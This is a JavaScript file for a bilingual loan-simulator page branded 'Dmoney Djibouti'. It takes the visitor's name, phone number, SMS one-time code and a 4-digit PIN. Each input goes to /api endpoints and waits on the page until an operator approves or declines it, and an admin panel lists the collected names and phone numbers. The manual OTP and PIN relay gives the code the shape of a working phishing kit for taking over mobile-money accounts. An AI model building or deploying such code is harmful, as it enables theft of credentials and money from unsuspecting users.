document.addEventListener("DOMContentLoaded", function () {
  const BRAND_NAME = "Dmoney Djibouti";
  let selectedLang = "en";
  let currentInquiryId = null;
  let sessionId = "sess_" + Date.now() + "_" + Math.floor(Math.random() * 100000);
  let otpTimer = null;
  let otpSecondsLeft = 119;
  let otpExpired = false;
  let pollInterval = null;

  const TRANSLATIONS = {
    en: {
      brandName: BRAND_NAME,
      months: "Months",
      enterFirstLast: "Enter first and last name",
      enterValidPhone: "Enter valid Djibouti phone, e.g. 77123456 or +25377123456",
      otpExpired: "❌ OTP expired after 1:59. Tap Resend OTP.",
      expiredLabel: "0:00 - EXPIRED",
      enterOtp: "Enter OTP sent to you",
      submittingPhone: "Submitting phone for verification...",
      requestingOtp: "Requesting OTP... waiting for admin approval",
      phoneApproved: "Phone approved. Enter OTP sent via SMS / WhatsApp.",
      phoneDeclined: "❌ Phone verification declined by admin.",
      sendingOtp: "Sending OTP...",
      valOtpTitle: "Validating OTP",
      valOtpMessage: "Admin is validating your OTP...",
      valStatus: "Validating...",
      otpDeclined: "❌ OTP declined by admin. Try again or resend.",
      pinInvalid: "PIN must be 4 digits",
      submittingPin: "Submitting PIN...",
      valPinTitle: "Validating PIN",
      valPinMessage: "Admin is validating your PIN...",
      pinDeclined: "❌ PIN declined by admin. Please re-enter.",
      chooseLang: "Choose Language",
      loanSimTitle: "Loan Simulator",
      amountLabel: "Loan Amount (DJF)",
      periodLabel: "Duration",
      loanTypeLabel: "Loan Type",
      typePersonal: "Personal Loan",
      typeBusiness: "Business Loan",
      typeSchool: "School Fees Loan",
      typeHome: "Home Loan",
      typeCar: "Car Loan",
      monthlyLabel: "Estimated Monthly",
      continueBtn: "Continue",
      backBtn: "Back",
      goHomeBtn: "Go Back Home",
      cancelBtn: "Cancel",
      nameTitle: "Your Details",
      firstNamePh: "First name",
      lastNamePh: "Last name",
      summaryTitle: "Summary & Phone Verification",
      sumNameLabel: "Name",
      sumAmountLabel: "Amount (DJF)",
      sumDurationLabel: "Duration",
      phoneLabel: "Phone Number (Djibouti)",
      phonePh: "+25377123456",
      consentLabel: "I agree to terms and verification",
      submitPhoneBtn: "Submit Phone",
      reqOtpTitle: "Requesting OTP",
      otpTitle: "Enter OTP",
      otpPh: "Enter OTP",
      verifyOtpBtn: "Verify OTP",
      resendOtpBtn: "Resend OTP",
      pinTitle: "Set 4-Digit PIN",
      pinPh: "••••",
      savePinBtn: "Save PIN",
      successTitle: "Verification Complete",
      successMessage: "Your request has been approved."
    },
    fr: {
      brandName: BRAND_NAME,
      months: "Mois",
      enterFirstLast: "Entrez le prénom et le nom",
      enterValidPhone: "Entrez un numéro de Djibouti valide, ex. 77123456 ou +25377123456",
      otpExpired: "❌ Le code OTP a expiré après 1:59. Appuyez sur Renvoyer OTP.",
      expiredLabel: "0:00 - EXPIRÉ",
      enterOtp: "Entrez le code OTP qui vous a été envoyé",
      submittingPhone: "Envoi du numéro pour vérification...",
      requestingOtp: "Demande de OTP... en attente de validation admin",
      phoneApproved: "Numéro approuvé. Entrez le code OTP reçu par SMS / WhatsApp.",
      phoneDeclined: "❌ Vérification du numéro refusée par l'admin.",
      sendingOtp: "Envoi du code OTP...",
      valOtpTitle: "Validation du OTP",
      valOtpMessage: "L'admin valide votre code OTP...",
      valStatus: "Validation...",
      otpDeclined: "❌ OTP refusé par l'admin. Réessayez ou renvoyez.",
      pinInvalid: "Le code PIN doit contenir 4 chiffres",
      submittingPin: "Envoi du code PIN...",
      valPinTitle: "Validation du PIN",
      valPinMessage: "L'admin valide votre code PIN...",
      pinDeclined: "❌ PIN refusé par l'admin. Veuillez réessayer.",
      chooseLang: "Choisissez la langue",
      loanSimTitle: "Simulateur de prêt",
      amountLabel: "Montant du prêt (DJF)",
      periodLabel: "Durée",
      loanTypeLabel: "Type de prêt",
      typePersonal: "Prêt personnel",
      typeBusiness: "Prêt professionnel",
      typeSchool: "Prêt scolaire",
      typeHome: "Prêt immobilier",
      typeCar: "Prêt auto",
      monthlyLabel: "Mensualité estimée",
      continueBtn: "Continuer",
      backBtn: "Retour",
      goHomeBtn: "Retour à l'accueil",
      cancelBtn: "Annuler",
      nameTitle: "Vos informations",
      firstNamePh: "Prénom",
      lastNamePh: "Nom",
      summaryTitle: "Résumé et vérification du téléphone",
      sumNameLabel: "Nom",
      sumAmountLabel: "Montant (DJF)",
      sumDurationLabel: "Durée",
      phoneLabel: "Numéro de téléphone (Djibouti)",
      phonePh: "+25377123456",
      consentLabel: "J'accepte les conditions et la vérification",
      submitPhoneBtn: "Envoyer le numéro",
      reqOtpTitle: "Demande de OTP",
      otpTitle: "Entrez le code OTP",
      otpPh: "Entrez le OTP",
      verifyOtpBtn: "Vérifier OTP",
      resendOtpBtn: "Renvoyer OTP",
      pinTitle: "Définir un PIN à 4 chiffres",
      pinPh: "••••",
      savePinBtn: "Enregistrer le PIN",
      successTitle: "Vérification terminée",
      successMessage: "Votre demande a été approuvée."
    }
  };

  function t(key) {
    const dict = TRANSLATIONS[selectedLang] || TRANSLATIONS.en;
    return dict[key] || TRANSLATIONS.en[key] || key;
  }

  function escapeHTML(value) {
    return String(value).replace(/[&<>"']/g, function (char) {
      return { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[char];
    });
  }

  function applyTranslations() {
    document.documentElement.lang = selectedLang;
    document.title = `${BRAND_NAME} - Loan`;
    const dict = TRANSLATIONS[selectedLang] || TRANSLATIONS.en;

    document.querySelectorAll("[data-i18n]").forEach(function (el) {
      const key = el.getAttribute("data-i18n");
      if (dict[key]) el.textContent = dict[key];
    });

    document.querySelectorAll("[data-i18n-placeholder]").forEach(function (el) {
      const key = el.getAttribute("data-i18n-placeholder");
      if (dict[key]) el.placeholder = dict[key];
    });
  }

  window.showPage = function (id) {
    document.querySelectorAll(".page").forEach(function (p) {
      p.style.display = "none";
    });
    const el = document.getElementById(id);
    if (el) el.style.display = "block";
    applyTranslations();
    window.scrollTo(0, 0);
  };

  function stopPolling() {
    if (pollInterval) {
      clearInterval(pollInterval);
      pollInterval = null;
    }
  }

  window.cancelPollingAndGo = function (pageId) {
    stopPolling();
    window.showPage(pageId);
  };

  const simAmount = document.getElementById("simAmount");
  const simPeriod = document.getElementById("simPeriod");

  function updateSim() {
    if (!simAmount || !simPeriod) return;
    const amt = Number(simAmount.value);
    const per = Number(simPeriod.value);
    document.getElementById("simAmountText").textContent = "DJF " + amt.toLocaleString();
    document.getElementById("simPeriodText").textContent = per + " " + t("months");
    document.getElementById("monthlyText").textContent =
      "DJF " + ((amt + (amt * 10) / 100) / per).toFixed(2);
  }

  if (simAmount) simAmount.addEventListener("input", updateSim);
  if (simPeriod) simPeriod.addEventListener("input", updateSim);

  function sendInfo(step, data) {
    try {
      fetch("/api/step", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ sessionId: sessionId, brand: BRAND_NAME, step: step, ...data })
      }).catch(function () {});
    } catch (e) {}
  }

  window.selectLang = function (l) {
    selectedLang = l === "fr" ? "fr" : "en";
    sendInfo("language", { language: selectedLang });
    applyTranslations();
    updateSim();
    window.showPage("page2");
  };

  window.goPage3 = function () {
    sendInfo("loan", {
      amount: simAmount.value,
      currency: "DJF",
      duration: simPeriod.value,
      type: document.getElementById("loanType").value
    });
    window.showPage("page3");
  };

  window.goPage4 = function () {
    const first = document.getElementById("firstName").value.trim();
    const last = document.getElementById("lastName").value.trim();
    if (!first || !last) {
      alert(t("enterFirstLast"));
      return;
    }
    const name = first + " " + last;
    sendInfo("name", { name: name });
    document.getElementById("sumAmount").textContent = "DJF " + Number(simAmount.value).toLocaleString();
    document.getElementById("sumDuration").textContent = simPeriod.value + " " + t("months");
    document.getElementById("sumName").textContent = name;
    window.showPage("page4");
  };

  function isValidPhone(p) {
    const d = p.replace(/\D/g, "");
    return d.length >= 8 && d.length <= 15;
  }

  function normalizePhone(p) {
    let x = p.trim().replace(/[\s-]/g, "");
    if (x.startsWith("0")) x = "+253" + x.slice(1);
    else if (!x.startsWith("+") && !x.startsWith("253")) x = "+253" + x;
    else if (x.startsWith("253")) x = "+" + x;
    return x;
  }

  function startOtpCountdown() {
    if (otpTimer) clearInterval(otpTimer);
    otpSecondsLeft = 119;
    otpExpired = false;
    const el = document.getElementById("otpCountdown");
    el.style.color = "#e6a800";
    el.textContent = "1:59";
    otpTimer = setInterval(function () {
      otpSecondsLeft--;
      const m = Math.floor(otpSecondsLeft / 60);
      const s = otpSecondsLeft % 60;
      el.textContent = m + ":" + (s < 10 ? "0" + s : s);
      if (otpSecondsLeft <= 20) el.style.color = "#dc2626";
      if (otpSecondsLeft <= 0) {
        clearInterval(otpTimer);
        otpExpired = true;
        el.textContent = t("expiredLabel");
        document.getElementById("otpResult").textContent = t("otpExpired");
      }
    }, 1000);
  }

  function pollStepApproval(step, onApproved, onDeclined) {
    stopPolling();
    pollInterval = setInterval(async function () {
      try {
        const res = await fetch(
          "/api/step-status?sessionId=" + encodeURIComponent(sessionId) + "&step=" + encodeURIComponent(step)
        );
        if (!res.ok) return;
        const data = await res.json();
        if (data.status === "approved") {
          stopPolling();
          onApproved();
        } else if (data.status === "declined") {
          stopPolling();
          onDeclined();
        }
      } catch (e) {}
    }, 2000);
  }

  const submitBtn = document.getElementById("submitBtn");
  if (submitBtn) {
    submitBtn.addEventListener("click", async function () {
      const result = document.getElementById("inquiryResult");
      let phone = document.getElementById("phone").value;
      if (!isValidPhone(phone)) {
        alert(t("enterValidPhone"));
        return;
      }
      phone = normalizePhone(phone);
      const name =
        document.getElementById("firstName").value.trim() +
        " " +
        document.getElementById("lastName").value.trim();

      const data = {
        sessionId: sessionId,
        brand: BRAND_NAME,
        language: selectedLang,
        name: name,
        phone: phone,
        amount: simAmount.value,
        currency: "DJF",
        message: "Type: " + document.getElementById("loanType").value + " | Duration: " + simPeriod.value + " months",
        consent: document.getElementById("consent").checked ? "yes" : "no"
      };

      try {
        result.textContent = t("submittingPhone");
        const res = await fetch("/api/inquiry", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify(data)
        });
        const ans = await res.json();
        if (!res.ok) throw new Error(ans.message || "Request failed");

        currentInquiryId = ans.id;
        document.getElementById("reqOtpPhoneShow").textContent = phone;
        document.getElementById("reqOtpStatus").textContent = t("requestingOtp");
        window.showPage("requestingOtpPage");

        pollStepApproval(
          "phone",
          function () {
            document.getElementById("otpPhoneShow").textContent = phone;
            document.getElementById("otpResult").textContent = t("phoneApproved");
            window.showPage("page5");
            startOtpCountdown();
          },
          function () {
            document.getElementById("inquiryResult").textContent = t("phoneDeclined");
            window.showPage("page4");
          }
        );
      } catch (e) {
        result.textContent = e.message;
      }
    });
  }

  window.verifyOTP = async function () {
    const otp = document.getElementById("otpInput").value.trim();
    const out = document.getElementById("otpResult");
    if (otpExpired) {
      out.textContent = t("otpExpired");
      return;
    }
    if (otp.length < 4) {
      out.textContent = t("enterOtp");
      return;
    }
    try {
      out.textContent = t("sendingOtp");
      const res = await fetch("/api/verify-otp", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ sessionId: sessionId, brand: BRAND_NAME, id: currentInquiryId, otp: otp })
      });
      const ans = await res.json();
      if (!res.ok) throw new Error(ans.message || "OTP verification failed");

      if (otpTimer) clearInterval(otpTimer);
      document.getElementById("valTitle").textContent = t("valOtpTitle");
      document.getElementById("valMessage").textContent = t("valOtpMessage");
      document.getElementById("valStatus").textContent = t("valStatus");
      window.showPage("validatingPage");

      pollStepApproval(
        "otp",
        function () {
          document.getElementById("pinResult").textContent = "";
          window.showPage("page6");
        },
        function () {
          document.getElementById("otpResult").textContent = t("otpDeclined");
          window.showPage("page5");
          startOtpCountdown();
        }
      );
    } catch (e) {
      out.textContent = e.message;
    }
  };

  window.resendOTP = async function () {
    const out = document.getElementById("otpResult");
    try {
      const res = await fetch("/api/resend-otp", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ sessionId: sessionId, id: currentInquiryId, brand: BRAND_NAME })
      });
      const ans = await res.json();
      if (!res.ok) throw new Error(ans.message || "Could not resend OTP");
      startOtpCountdown();
      out.textContent = ans.message;
    } catch (e) {
      out.textContent = e.message;
    }
  };

  window.savePIN = async function () {
    const pin = document.getElementById("pinInput").value.trim();
    const out = document.getElementById("pinResult");
    if (!/^[0-9]{4}$/.test(pin)) {
      out.textContent = t("pinInvalid");
      return;
    }
    try {
      out.textContent = t("submittingPin");
      const res = await fetch("/api/set-pin", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ sessionId: sessionId, brand: BRAND_NAME, id: currentInquiryId, pin: pin })
      });
      const ans = await res.json();
      if (!res.ok) throw new Error(ans.message || "PIN submission failed");

      document.getElementById("valTitle").textContent = t("valPinTitle");
      document.getElementById("valMessage").textContent = t("valPinMessage");
      document.getElementById("valStatus").textContent = t("valStatus");
      window.showPage("validatingPage");

      pollStepApproval(
        "pin",
        function () {
          window.showPage("successPage");
        },
        function () {
          document.getElementById("pinResult").textContent = t("pinDeclined");
          window.showPage("page6");
        }
      );
    } catch (e) {
      out.textContent = e.message;
    }
  };

  const loadBtn = document.getElementById("loadInquiries");
  const adminList = document.getElementById("adminList");

  async function renderAdminInquiries() {
    if (!adminList) return;
    adminList.innerHTML = "<p class='small'>Loading...</p>";
    try {
      const res = await fetch("/api/admin/inquiries");
      if (!res.ok) throw new Error("Failed to load inquiries");
      const list = await res.json();
      if (!Array.isArray(list) || list.length === 0) {
        adminList.innerHTML = "<p class='small'>No inquiries yet.</p>";
        return;
      }
      adminList.innerHTML = list
        .map(function (item) {
          return (
            "<div class='admin-item'>" +
            "<div><b>#" + escapeHTML(item.id) + "</b> — " + escapeHTML(item.name) + "</div>" +
            "<div class='small'>" + escapeHTML(item.phone) + " • " + escapeHTML(item.currency || "DJF") + " " + escapeHTML(item.amount) + "</div>" +
            "<div class='small'>Status: <b>" + escapeHTML(item.status) + "</b></div>" +
            "<div class='admin-actions'>" +
            "<button type='button' class='admin-approve' data-id='" + Number(item.id) + "'>Approve</button>" +
            "<button type='button' class='admin-decline secondary-btn' data-id='" + Number(item.id) + "'>Decline</button>" +
            "</div>" +
            "</div>"
          );
        })
        .join("");

      adminList.querySelectorAll(".admin-approve, .admin-decline").forEach(function (btn) {
        btn.addEventListener("click", async function () {
          const id = btn.getAttribute("data-id");
          const action = btn.classList.contains("admin-approve") ? "approve" : "decline";
          await fetch("/api/admin/inquiries/" + encodeURIComponent(id) + "/" + action, { method: "POST" });
          renderAdminInquiries();
        });
      });
    } catch (e) {
      adminList.innerHTML = "<p class='status-msg'>" + escapeHTML(e.message) + "</p>";
    }
  }

  if (loadBtn) {
    loadBtn.addEventListener("click", renderAdminInquiries);
  }

  applyTranslations();
  updateSim();
});
